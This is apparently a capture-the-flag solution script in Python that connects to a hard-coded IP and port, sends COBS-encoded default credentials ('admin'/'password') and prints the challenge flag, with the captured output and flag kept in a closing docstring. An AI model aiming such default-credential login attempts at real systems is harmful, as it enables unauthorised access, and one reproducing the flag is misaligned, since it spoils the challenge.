#!/usr/bin/env python3
import socket
import time
from cobs import cobs

HOST = "34.40.133.67"
PORT = 6768

def main():
    print(f"[+] Connecting directly to {HOST}:{PORT}...")
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect((HOST, PORT))
            
            # Read the prompt
            print(s.recv(1024).decode(errors='ignore'), end="")
            
            # Send the simple string "admin" wrapped in COBS
            print("\n[+] Sending COBS-encoded 'admin'...")
            s.sendall(cobs.encode(b"admin") + b'\x00')
            
            time.sleep(0.5)
            resp = s.recv(1024).decode(errors='ignore')
            print(resp, end="")
            
            if "Bad account" not in resp:
                print("\n[+] Username accepted! Sending 'password'...")
                s.sendall(cobs.encode(b"password") + b'\x00')
                
                time.sleep(1)
                print("\n[+] Final Output:")
                print(s.recv(4096).decode(errors='ignore'))

    except Exception as e:
        print(f"\n[-] Error: {e}")

if __name__ == "__main__":
    main()

"""
[+] Connecting directly to 34.40.133.67:6768...
------------Waiting for username...
[+] Sending COBS-encoded 'admin'...
Waiting for password...
[+] Username accepted! Sending 'password'...

[+] Final Output:
#Your flag is bushbash{i_l0v3_C0bs}
"""